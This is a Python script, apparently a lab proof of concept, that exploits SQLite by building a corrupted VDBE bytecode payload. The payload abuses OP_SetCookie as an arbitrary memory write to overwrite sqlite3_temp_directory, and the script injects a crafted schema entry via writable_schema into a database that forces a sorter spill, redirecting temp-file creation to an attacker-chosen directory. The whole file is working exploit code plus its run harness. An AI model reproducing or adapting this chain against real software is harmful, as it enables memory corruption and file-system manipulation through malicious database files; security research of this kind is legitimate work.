#!/usr/bin/env python3
"""exp_rfw.py - lab demo: the corrupted Vdbe program (OP_SetCookie after the
aData low32 pivot) writes a path string into a scratch buffer and the 8-byte
pointer into the real global `sqlite3_temp_directory` of the lab binary.
Then a SECOND VACUUM (sorter spill DB), in the SAME process, opens its temp
file through unixGetTempname() -> the chosen directory.

Usage: exp_rfw.py [--tag NAME] [--control] [--no-phase2]
  --control   : payload = trampoline + Halt(11) only (no write)
"""
import argparse, os, subprocess, sys
HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import common, gen_ff
from mkprog import op, check_framing   # noqa: E402

CHOSEN = '/tmp/rfw_chosen'
HALT_P1 = int(os.environ.get('NBRFW_HALT_P1', '11'))


def bswap32(v):
    return int.from_bytes((v & 0xffffffff).to_bytes(4, 'big'), 'little')


def make_payload(scratch, ptr_addr, path_bytes, write=True):
    """901-byte payload: trampoline Goto(8) x8, then
       pivot SetCookie(P1=2,P2=301,P3=bswap32(scratch-36))
       SetCookie(P1=2,P2=i,P3=path dword i)          (path bytes, big-endian P3)
       SetCookie(P1=2,P2=d/4,P3=bswap32(low32(ptr))) and P2+1 (high32)
       Halt(P1=11)
    """
    ops = [op('Goto', p2=8) for _ in range(8)]
    if write:
        assert len(path_bytes) % 4 == 0
        ops.append(op('SetCookie', p1=2, p2=301, p3=bswap32((scratch - 36) & 0xffffffff)))
        for i in range(0, len(path_bytes), 4):
            ops.append(op('SetCookie', p1=2, p2=i // 4, p3=int.from_bytes(path_bytes[i:i + 4], 'big')))
        delta = ptr_addr - scratch
        assert delta % 4 == 0, hex(delta)
        base = (delta // 4) & 0xffffffff
        lo = scratch & 0xffffffff      # value stored = &scratch (the path string)
        hi = (scratch >> 32) & 0xffffffff
        ops.append(op('SetCookie', p1=2, p2=base, p3=bswap32(lo)))
        ops.append(op('SetCookie', p1=2, p2=(base + 1) & 0xffffffff, p3=bswap32(hi)))
    ops.append(op('Halt', p1=HALT_P1, p2=2))
    return mkprog_make(ops)


def mkprog_make(ops):
    return common.mkprog.make_payload(ops)


def run(tag='rw1', control=False, phase2=True, collect=False):
    pa = common.probe()
    T = pa['tempdirp']            # &sqlite3_temp_directory (non-PIE, low address)
    scratch = pa['scratch']       # char nb_rfw_path[64]
    assert (T >> 32) == 0 and (scratch >> 32) == 0
    path = CHOSEN.encode() + b'\0'
    while len(path) % 4:
        path += b'\0'
    pay = make_payload(scratch, T, path, write=not control)
    ok, est, out = check_framing(pay)
    nops = 8 + (0 if control else (1 + len(path) // 4 + 2)) + 1
    print('tempdirp=%#x scratch=%#x path=%r (%d bytes) opcodes=%d framing=%s est=%d outlen=%d'
          % (T, scratch, path, len(path), nops, ok, est, len(out)))
    if not ok:
        print('WARNING: framing not transparent')
    os.makedirs(CHOSEN, exist_ok=True)
    for f in os.listdir(CHOSEN):
        os.remove(os.path.join(CHOSEN, f))
    os.makedirs(common.WORK, exist_ok=True)
    src = os.path.join(common.WORK, 'src_%s.db' % tag)
    db = os.path.join(common.WORK, '%s.db' % tag)
    outdb = os.path.join(common.WORK, 'o%s.db' % tag)
    common.gen_pw.build(src, pay, 42, 1016, None)
    gen_ff.build(src, db, [])
    # phase-2 DB: plain smuggled DB whose SELECT forces a sorter spill (300k rows)
    db2 = os.path.join(common.WORK, 'sortdb.db')
    out2 = os.path.join(common.WORK, 'osort_%s.db' % tag)
    if not os.path.exists(db2):
        import sqlite3
        con = sqlite3.connect(db2)
        con.executescript("CREATE VIEW pwn AS SELECT 1 AS z; CREATE TABLE victim(x); INSERT INTO victim VALUES(5); PRAGMA writable_schema=ON;")
        sel = ("CREATE TABLE IF NOT EXISTS pwn AS SELECT printf('%060d', x) AS s FROM "
               "(WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c WHERE x<120000) SELECT x FROM c) "
               "ORDER BY substr(s,20,10) DESC")
        con.execute("INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',2,?)", (sel,))
        con.commit(); con.execute("PRAGMA writable_schema=RESET"); con.commit(); con.close()
    for f in (outdb, out2):
        if os.path.exists(f):
            os.remove(f)
    log = os.path.join(common.HERE, '..', 'logs', '%s.fs.log' % tag)
    if os.path.exists(log):
        os.remove(log)
    env = dict(os.environ, NBRFW_TRACE='1', NBRFW_LOG=log, LD_PRELOAD=os.path.join(common.WORK, 'trace_fs.so'),
               NB_JOP_TRACE='0', NB_SETCOOKIE='1', NB_FTSTAB='0')
    args = [common.SIM, 'run', db, outdb]
    args += [db2, out2] if phase2 else ['-', '-']
    p = subprocess.run(args, capture_output=True, text=True, env=env, timeout=300)
    errp = os.path.join(common.HERE, '..', 'logs', '%s.err' % tag)
    outp = os.path.join(common.HERE, '..', 'logs', '%s.out' % tag)
    open(errp, 'w').write(p.stderr)
    open(outp, 'w').write(p.stdout)
    print('=== %s exit=%d' % (tag, p.returncode))
    for l in (p.stdout + '\n' + p.stderr).splitlines():
        if any(k in l for k in ('VACUUM', 'VACUUM2', 'NBRFW_TEMPNAME', 'NBRFW_TEMPDIR_AFTER', 'NBRFW_SEGV',
                                'NBRFW_SET_TMPDIR', 'NBSEGV ', 'NBRFW_XOPEN', 'NBSETCOOKIE')):
            print('  ', l[:220])
    if os.path.exists(log):
        fs = open(log).read().splitlines()
        sel = [l for l in fs if ('etilqs' in l or 'rfw_chosen' in l or 'o_%s' % tag in l or '-journal' in l)]
        print('  [fs] %d lines, interesting %d:' % (len(fs), len(sel)))
        for l in sel[:20]:
            print('    ', l[:200])
    print('  [chosen dir] contents after run:', os.listdir(CHOSEN))
    return p


if __name__ == '__main__':
    ap = argparse.ArgumentParser()
    ap.add_argument('--tag', default='rw1')
    ap.add_argument('--control', action='store_true')
    ap.add_argument('--no-phase2', action='store_true')
    a = ap.parse_args()
    run(tag=a.tag, control=a.control, phase2=not a.no_phase2)
